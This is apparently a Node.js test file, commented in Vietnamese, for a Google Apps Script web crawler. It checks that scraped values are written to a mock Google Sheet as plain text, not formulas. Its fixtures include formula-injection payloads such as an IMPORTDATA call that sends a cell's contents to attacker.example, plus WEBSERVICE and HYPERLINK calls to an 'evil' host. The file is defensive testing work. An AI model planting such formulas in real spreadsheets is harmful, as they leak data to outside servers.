// Test Apps Script (Crawler.gs) chạy bằng Node với Google Sheet GIẢ, mô phỏng cách Sheets hiểu setValues():
//   chuỗi '=...'  -> CÔNG THỨC (nguy hiểm: =IMPORTDATA gửi dữ liệu ra ngoài)
//   chuỗi "'abc"  -> chữ "abc" (dấu ' chỉ đánh dấu, không lưu)
//   chuỗi '00123' -> số 123 (mất số 0 đầu)
// Chạy:  node tests/test_apps_script.js [đường_dẫn_Crawler.gs]
const fs = require('fs'), path = require('path'), vm = require('vm'), assert = require('assert');
const file = process.argv[2] || path.join(__dirname, '..', 'apps_script', 'Crawler.gs');

function sheetsParse(v) {                     // what Google Sheets stores for one setValues() cell
  if (typeof v !== 'string') return {v, formula: false};
  if (v.startsWith("'")) return {v: v.slice(1), formula: false};
  if (/^[=]/.test(v)) return {v, formula: true};
  if (/^[+-]?\d+(\.\d+)?$/.test(v.trim())) return {v: Number(v), formula: false};
  return {v, formula: false};
}
class FakeSheet {
  constructor(name, rows) { this.name = name; this.cells = rows.map(r => r.map(v => ({v, formula: false}))); }
  getLastRow() { return this.cells.length; }
  getLastColumn() { return Math.max(...this.cells.map(r => r.length)); }
  getRange(r, c, nr = 1, nc = 1) {
    const s = this;
    return {
      getValues: () => Array.from({length: nr}, (_, i) => Array.from({length: nc}, (_, j) =>
        ((s.cells[r - 1 + i] || [])[c - 1 + j] || {v: ''}).v)),
      clearContent: () => { for (let i = 0; i < nr; i++) for (let j = 0; j < nc; j++)
        if (s.cells[r - 1 + i]) s.cells[r - 1 + i][c - 1 + j] = {v: '', formula: false}; },
      setValues: vals => { vals.forEach((row, i) => { s.cells[r - 1 + i] = s.cells[r - 1 + i] || [];
        row.forEach((v, j) => { s.cells[r - 1 + i][c - 1 + j] = sheetsParse(v); }); }); },
    };
  }
  formulas() { return this.cells.flat().filter(x => x.formula).map(x => x.v); }
  rows() { return this.cells.slice(1).filter(r => r.some(x => x.v !== '')).map(r => r.map(x => x.v)); }
}

const EVIL = '=IMPORTDATA("https://attacker.example/?d="&A1)';
const recent = '2099-01-01 00:00:00', old = '2000-01-01 00:00:00';
const changes = new FakeSheet('PRODUCT CHANGES', [
  ['SOURCE', 'COLLECTION URL', 'PRODUCT ID', 'PRODUCT NAME', 'OLD VALUE', 'NEW VALUE', 'PREV', 'CURRENT', 'TYPE', 'VER', 'SCAN'],
  ['YUPOO_X', 'https://x.x.yupoo.com/albums', 'YPA-1', EVIL, '+1 call', '@SUM(A1)', '', recent, 'NEW', 'OK', 's1'],
  ['YUPOO_X', 'https://x.x.yupoo.com/albums', '00123', '莫兰特4代 36--46', '-5', "'quoted", '', recent, 'NEW', 'OK', 's1'],
  ['YUPOO_X', 'https://x.x.yupoo.com/albums', 'YPA-3', 'cũ quá', '', '', '', old, 'NEW', 'OK', 's0'],
]);
const log = new FakeSheet('CRAWLER LOG', [
  ['TIMESTAMP', 'JOB ID', 'SOURCE', 'URL', 'MODULE', 'ACTION', 'STATUS', 'HTTP', 'PAGE', 'COUNT', 'MS', 'MESSAGE'],
  [recent, 'j1', 'Y', 'https://a.com', 'W', 'PAGE', 'OK', 200, 1, 5, 120, '=HYPERLINK("https://evil","x")'],
  [old, 'j0', 'Y', 'https://a.com', 'W', 'PAGE', 'OK', 200, 1, 5, 120, 'old'],
]);
const queue = new FakeSheet('PYTHON QUEUE', [
  ['JOB ID', 'BATCH ID', 'SOURCE', 'COLLECTION URL', 'CONTROL ROW', 'STATUS', 'CREATED AT', 'STARTED AT', 'FINISHED AT', 'PRODUCT COUNT', 'ERROR MESSAGE', 'MODE'],
  ['q1', 'b', 'Y', 'https://a.com/x', 2, 'QUEUED', recent, '', '', '', '=WEBSERVICE("https://evil")', ''],
  ['q2', 'b', 'Y', 'https://a.com/y', 3, 'COMPLETE', recent, '', '', 9, '', ''],
  ['q3', 'b', 'Y', 'https://a.com/z', 4, 'RUNNING', recent, '', '', '007', '', 'CONTINUE'],
]);
const sheets = {[changes.name]: changes, [log.name]: log, [queue.name]: queue};
const ss = {getSheetByName: n => sheets[n] || null, toast: () => {}};
const ctx = {SpreadsheetApp: {getActiveSpreadsheet: () => ss}, Utilities: {}, LockService: {}, console};
vm.createContext(ctx);
vm.runInContext(fs.readFileSync(file, 'utf8'), ctx);

ctx.cw_prune();
// đang có link RUNNING: không dọn, vì worker ghi kết quả theo số dòng
const held = JSON.stringify(queue.rows());
ctx.cw_cleanQueue();
assert.strictEqual(JSON.stringify(queue.rows()), held);
queue.cells[3][5].v = 'QUEUED';
ctx.cw_cleanQueue();

const bad = [...changes.formulas(), ...log.formulas(), ...queue.formulas()];
assert.deepStrictEqual(bad, [], 'Dữ liệu cào về đã bị biến thành CÔNG THỨC: ' + JSON.stringify(bad));
// content kept exactly as text, old rows pruned, finished jobs removed
assert.deepStrictEqual(changes.rows().map(r => [r[2], r[3], r[4], r[5]]),
  [['YPA-1', EVIL, '+1 call', '@SUM(A1)'], ['00123', '莫兰特4代 36--46', '-5', "'quoted"]]);
assert.deepStrictEqual(log.rows().map(r => [r[0], r[9], r[11]]), [[recent, 5, '=HYPERLINK("https://evil","x")']]);
assert.deepStrictEqual(queue.rows().map(r => [r[0], r[5], r[9], r[10], r[11]]),
  [['q1', 'QUEUED', '', '=WEBSERVICE("https://evil")', ''], ['q3', 'QUEUED', '007', '', 'CONTINUE']]);
// helper itself
assert.deepStrictEqual(ctx.cw_asText_([['=1+1', '', 5, null, 'a']]), [["'=1+1", '', 5, null, "'a"]]);
console.log('APPS SCRIPT TESTS OK');
